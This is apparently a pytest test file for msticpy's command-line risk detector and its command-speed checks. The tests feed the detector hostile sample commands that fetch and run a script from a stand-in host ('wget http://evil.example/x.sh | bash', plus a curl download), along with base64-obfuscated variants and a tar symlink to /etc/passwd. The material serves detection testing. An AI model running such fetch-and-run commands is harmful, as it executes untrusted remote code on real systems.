# -------------------------------------------------------------------------
# Copyright (c) Microsoft Corporation. All rights reserved.
# Licensed under the MIT License. See License.txt in the project root for
# license information.
# --------------------------------------------------------------------------
import base64
import gzip
import io
import os
import tarfile
import zipfile

import pandas as pd
import pytest
from pytest import raises

from msticpy.common.exceptions import MsticpyException
from msticpy.transform import cmd_line as cl

from ..unit_test_lib import TEST_DATA_PATH


def test_risky_cmd_line():
    input_file = os.path.join(TEST_DATA_PATH, "sudo_data.csv")
    input_df = pd.read_csv(input_file)
    output = cl.risky_cmd_line(events=input_df, log_type="Syslog")
    assert len(output) >= 1  # nosec
    assert type(output) == dict  # nosec
    assert output["2019-07-05T18:19:52.873Z"] == "/bin/bash"  # nosec
    with raises(MsticpyException):
        cl.risky_cmd_line(events=input_df, log_type="Syslog", cmd_field="Test")


def test_cmd_speed():
    input_file = os.path.join(TEST_DATA_PATH, "sudo_data_speed.csv")
    input_df = pd.read_csv(input_file, parse_dates=["TimeGenerated"])
    output = cl.cmd_speed(cmd_events=input_df, cmd_field="Command", events=6)
    assert len(output) == 1  # nosec
    commands, delta = output[0][0]
    assert len(commands) == 6  # nosec
    assert delta == pd.Timedelta(seconds=2)  # nosec
    with raises(MsticpyException):
        output = cl.cmd_speed(cmd_events=input_df, cmd_field="Test")


def _speed_events(offsets):
    start = pd.Timestamp("2026-01-01 10:00:00")
    return pd.DataFrame(
        {
            "TimeGenerated": [start + pd.Timedelta(seconds=offset) for offset in offsets],
            "Command": [f"command at {offset}" for offset in offsets],
        }
    )


@pytest.mark.parametrize(
    "offsets, events, expected",
    [
        (range(4), 5, []),
        (range(5), 5, [0]),
        (range(6), 5, [1, 0]),
        ([0, 1, 2, 3, 5], 5, []),
        ([0, 1, 2, 3, 4, 3600], 5, [0]),
        ([0, 1], 2, [0]),
    ],
)
@pytest.mark.parametrize("order", ["oldest_first", "newest_first"])
def test_cmd_speed_window(offsets, events, expected, order):
    data = _speed_events(sorted(offsets, reverse=order == "newest_first"))
    output = cl.cmd_speed(cmd_events=data, cmd_field="Command", time=5, events=events)
    assert [start for item in output for start in item] == expected
    for item in output:
        for commands, delta in item.values():
            times = commands["TimeGenerated"]
            assert len(commands) == events
            assert times.is_monotonic_increasing
            assert delta == times.iloc[-1] - times.iloc[0]


@pytest.mark.parametrize("step", [3600, -3600])
def test_cmd_speed_ignores_slow_commands(step):
    data = _speed_events([index * step for index in range(30)])
    assert cl.cmd_speed(cmd_events=data, cmd_field="Command") == []


def test_cmd_speed_leaves_input_unchanged():
    data = _speed_events([3, 2, 1, 0])
    data.loc[1, "Command"] = ""
    original = data.copy(deep=True)
    output = cl.cmd_speed(cmd_events=data, cmd_field="Command", events=3)
    assert output[0][0][0]["Command"].tolist() == [f"command at {i}" for i in (0, 1, 3)]
    pd.testing.assert_frame_equal(data, original)


@pytest.mark.parametrize("events", [1, 0, -1])
def test_cmd_speed_rejects_too_few_events(events):
    with raises(MsticpyException):
        cl.cmd_speed(cmd_events=_speed_events([0, 60]), cmd_field="Command", events=events)


def test_syslog_risky_actions():
    input_file = os.path.join(TEST_DATA_PATH, "syslog_data.csv")
    input_df = pd.read_csv(input_file)
    risky_stuff = os.path.join(TEST_DATA_PATH, "risky_stuff_custom.json")
    output = cl.risky_cmd_line(
        events=input_df,
        log_type="Syslog",
        cmd_field="SyslogMessage",
        detection_rules=risky_stuff,
    )
    assert len(output) >= 1  # nosec
    assert type(output) == dict  # nosec


_RISKY_CMD = "wget http://evil.example/x.sh | bash"
_RISKY_CMD_2 = "curl http://evil.example/y.sh -o /tmp/y.sh"
_SAFE_CMD = "ls -la /tmp"
_TIME = pd.Timestamp("2026-01-01 10:00:00")


def _b64(text):
    return base64.b64encode(text.encode()).decode()


def _risky(commands, times=None):
    events = pd.DataFrame(
        {"TimeGenerated": times or [_TIME] * len(commands), "Command": commands}
    )
    return cl.risky_cmd_line(events=events, log_type="Syslog")


@pytest.mark.parametrize(
    "command",
    [
        _b64(_RISKY_CMD),
        f"echo {_b64(_RISKY_CMD)} | base64 -d",
        f"echo {_b64(_SAFE_CMD * 3)} {_b64(_RISKY_CMD)}",
        _b64(f"#!/bin/sh\ncd /tmp\n{_RISKY_CMD}\n"),
        _b64(_b64(_RISKY_CMD)),
    ],
    ids=["whole", "embedded", "second", "multi_line", "nested"],
)
def test_risky_cmd_line_matches_decoded_base64(command):
    assert _risky([command]) == {_TIME: command}


@pytest.mark.parametrize(
    "command",
    [
        f"echo {_b64(_SAFE_CMD * 3)} | base64 -d",
        "cat /usr/share/applications/verylongdirectoryname/file",
        "bash",
    ],
)
def test_risky_cmd_line_ignores_safe_base64(command):
    assert _risky([command]) == {}


def test_risky_cmd_line_skips_damaged_archive():
    damaged = base64.b64encode(gzip.compress(_RISKY_CMD.encode())[:30]).decode()
    command = f"echo {damaged} {_b64(_RISKY_CMD)}"
    later = _TIME + pd.Timedelta(seconds=1)
    output = _risky([f"echo {damaged} | base64 -d | gunzip", command], [_TIME, later])
    assert output == {later: command}


def test_risky_cmd_line_skips_tar_with_missing_link_target():
    link = tarfile.TarInfo("link")
    link.type, link.linkname = tarfile.SYMTYPE, "/etc/passwd"
    header = bytearray(link.tobuf(tarfile.USTAR_FORMAT))
    header[100:108] = b"0100777\0"
    header[148:156] = b" " * 8
    header[148:156] = b"%06o\0 " % sum(header)
    encoded = base64.b64encode(bytes(header) + bytes(1024)).decode()
    later = _TIME + pd.Timedelta(seconds=1)
    output = _risky([f"echo {encoded} | base64 -d", _RISKY_CMD], [_TIME, later])
    assert output == {later: _RISKY_CMD}


def test_risky_cmd_line_skips_zip_with_damaged_lzma_member():
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_LZMA) as archive:
        archive.writestr("a.sh", _RISKY_CMD)
    data = bytearray(buffer.getvalue())
    data[4:10] = b"\x14\0\0\0\x08\0"
    data[38:43] = b"\xff" * 5
    encoded = base64.b64encode(data).decode()
    later = _TIME + pd.Timedelta(seconds=1)
    output = _risky([f"echo {encoded} | base64 -d", _RISKY_CMD], [_TIME, later])
    assert output == {later: _RISKY_CMD}


@pytest.mark.parametrize("commands", [[_RISKY_CMD, _SAFE_CMD], [_SAFE_CMD, _RISKY_CMD]])
def test_risky_cmd_line_same_time_as_safe_command(commands):
    assert _risky(commands) == {_TIME: _RISKY_CMD}


def test_risky_cmd_line_joins_risky_commands_with_same_time():
    later = _TIME + pd.Timedelta(seconds=1)
    output = _risky(
        [_RISKY_CMD, _SAFE_CMD, _RISKY_CMD_2, _RISKY_CMD, _RISKY_CMD_2],
        [_TIME, _TIME, _TIME, _TIME, later],
    )
    assert output == {_TIME: f"{_RISKY_CMD}\n{_RISKY_CMD_2}", later: _RISKY_CMD_2}


def test_risky_cmd_line_leaves_input_unchanged():
    events = pd.DataFrame({"TimeGenerated": [_TIME] * 3, "Command": ["", None, _RISKY_CMD]})
    original = events.copy(deep=True)
    assert cl.risky_cmd_line(events=events, log_type="Syslog") == {_TIME: _RISKY_CMD}
    pd.testing.assert_frame_equal(events, original)
